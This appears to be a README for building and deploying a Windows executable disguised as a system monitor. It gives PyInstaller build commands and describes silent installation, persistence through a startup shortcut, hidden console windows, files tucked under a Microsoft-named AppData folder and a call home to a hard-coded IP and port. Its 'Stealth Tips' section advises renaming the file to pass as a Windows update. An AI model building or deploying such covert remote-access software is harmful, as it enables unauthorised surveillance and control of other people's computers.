# Build sysmon-setup.exe on Windows

## Quick Build (1 command)

Open PowerShell or CMD on Windows and run:

```batch
cd C:\path\to\sysmon
pip install pyinstaller Pillow psutil
python -m PyInstaller --onefile --name "sysmon" --noconsole setup_utility.py
```

The EXE will be in `dist\sysmon-setup.exe`

## What the Installer Does

When you run `sysmon-setup.exe` on a Windows machine:

1. ✅ Checks if Python is installed
2. ✅ Downloads and installs Python silently if not found
3. ✅ Installs Pillow and psutil packages
4. ✅ Copies monitor script to `%APPDATA%\Microsoft\SysMon\`
5. ✅ Adds to Windows startup (runs on boot)
6. ✅ Starts the monitor immediately
7. ✅ Hides all console windows

## Files Created

- `%APPDATA%\Microsoft\SysMon\sysmon_update.py` - The monitor script
- `Startup\SysMon.lnk` - Startup shortcut

## Network Setup

The monitor connects to: **2.212.225.119:5555**

To change the IP, edit `setup_utility.py` before building:
```python
SERVER_IP = "YOUR_IP_HERE"
```

## Test Before Deploying

1. Build the EXE on Windows
2. Run it on a test machine
3. On Bazzite, run `./start_dashboard.sh`
4. Open http://localhost:8080
5. Click "Start Server"
6. The test machine should connect automatically

## Stealth Tips

- Rename `sysmon-setup.exe` to `system-update.exe` or `windows-check.exe`
- The installer runs silently with no visible windows
- Files are hidden in `%APPDATA%\Microsoft\SysMon\`
- Uses a generic name that looks legitimate
